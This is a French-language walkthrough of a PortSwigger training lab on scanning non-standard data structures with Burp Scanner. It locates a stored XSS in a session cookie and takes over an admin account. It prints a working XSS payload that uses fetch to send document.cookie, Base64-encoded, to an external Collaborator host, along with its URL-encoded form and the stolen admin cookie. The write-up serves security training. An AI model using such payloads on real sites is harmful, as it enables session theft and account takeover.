---
icon: suitcase
---

# Analyse de structures de données non standard

### Scanning non-standard data structures

{% embed url="https://portswigger.net/web-security/essential-skills/using-burp-scanner-during-manual-testing/lab-scanning-non-standard-data-structures" %}

**Contexte du laboratoire**

Ce laboratoire contient une vulnérabilité difficile à identifier manuellement, car elle se trouve dans une **structure de données non standard**.\
L’objectif est d’utiliser **Burp Scanner**, en particulier la fonctionnalité **Scan selected insertion point**, afin de détecter la vulnérabilité, puis de l’exploiter manuellement pour **supprimer l’utilisateur `carlos`**.

Identifiants fournis :

* **Utilisateur** : wiener
* **Mot de passe** : peter

**Étape 1 – Authentification**

On se connecte à l’application via la page de login avec les identifiants fournis.

<figure><img src="../../.gitbook/assets/image (3116).png" alt=""><figcaption></figcaption></figure>

**Étape 2 – Scan ciblé sur un point d’insertion**

Au lieu de lancer un scan global, on effectue un scan très ciblé :

* On intercepte une requête authentifiée.
* On sélectionne uniquement la **valeur du cookie de session**.

<figure><img src="../../.gitbook/assets/image (3117).png" alt=""><figcaption></figcaption></figure>

* On lance **Burp Scanner → Scan selected insertion point** sur cet élément précis.

Ce scan minimaliste permet d’analyser une zone rarement testée manuellement : la structure interne du cookie.

<figure><img src="../../.gitbook/assets/image (3119).png" alt=""><figcaption></figcaption></figure>

**Étape 3 – Détection de la vulnérabilité**

Burp Scanner identifie une vulnérabilité de type :

* **Cross-Site Scripting (XSS) stocké**

La charge utile détectée est injectée directement dans le cookie de session.

<figure><img src="../../.gitbook/assets/image (3120).png" alt=""><figcaption></figcaption></figure>

Exemple de payload initial détecté :

{% code overflow="wrap" %}
```bash
Cookie: session='"><svg/onload=fetch`//uqo5wxufqik239ij6afcc710crik6hu6.oastify\.oastify.com`>:7eQqV1q8zph4P71fADS843xTb5B9ev5V
```
{% endcode %}

**Étape 4 – Exfiltration de la cookie via Burp Collaborator**

On adapte le payload pour exfiltrer le contenu de `document.cookie` vers notre serveur Collaborator, encodé en Base64 :

{% code overflow="wrap" %}
```bash
Cookie: session='"><svg/onload=fetch(`//uqo5wxufqik239ij6afcc710crik6hu6\.oastify.com/${btoa(document.cookie)}`)>:7eQqV1q8zph4P71fADS843xTb5B9ev5V
```
{% endcode %}

Ensuite, on **URL-encode** le payload avant de l’injecter :

```bash
'%22%3e%3csvg%2fonload%3dfetch(%60%2f%2fuqo5wxufqik239ij6afcc710crik6hu6%5c.oastify.com%2f%24%7bbtoa(document.cookie)%7d%60)%3e%3a7eQqV1q8zph4P71fADS843xTb5B9ev5V
```

<figure><img src="../../.gitbook/assets/image (3121).png" alt=""><figcaption></figcaption></figure>

**Étape 5 – Récupération et décodage de la cookie admin**

Le serveur Collaborator reçoit une requête contenant la cookie encodée en Base64 :

```bash
GET
/c2Vzc2lvbj1hZG1pbmlzdHJhdG9yJTNhelJETWFQTzlaZHhiMGdvZ1NMOTJFMVFOeFFncVQ1dHY7IHNlY3JldD1TTjhvd081cHQ3d2Zsb2IxVkhSWG11U2E1YmI4MmlHWDsgc2Vzc2lvbj1hZG1pbmlzdHJhdG9yJTNhelJETWFQTzlaZHhiMGdvZ1NMOTJFMVFOeFFncVQ1dHY=
```

Après décodage, on obtient :

```bash
session=administrator%3azRDMaPO9Zdxb0gogSL92E1QNxQgqT5tv; secret=SN8owO5pt7wflob1VHRXmuSa5bb82iGX; session=administrator%3azRDMaPO9Zdxb0gogSL92E1QNxQgqT5tv
```

<figure><img src="../../.gitbook/assets/image (3122).png" alt=""><figcaption></figcaption></figure>

**Étape 6 – Accès administrateur et exploitation finale**

En utilisant la cookie de session de l’administrateur :

* On accède à l’interface **admin**.
* Une page interne de **logs** est accessible.
* Cette page affichait les cookies sans filtrage, ce qui explique la persistance du **XSS stocké**.
* Il est alors possible de supprimer l’utilisateur **carlos** et de valider le laboratoire.

<figure><img src="../../.gitbook/assets/image (3123).png" alt=""><figcaption></figcaption></figure>
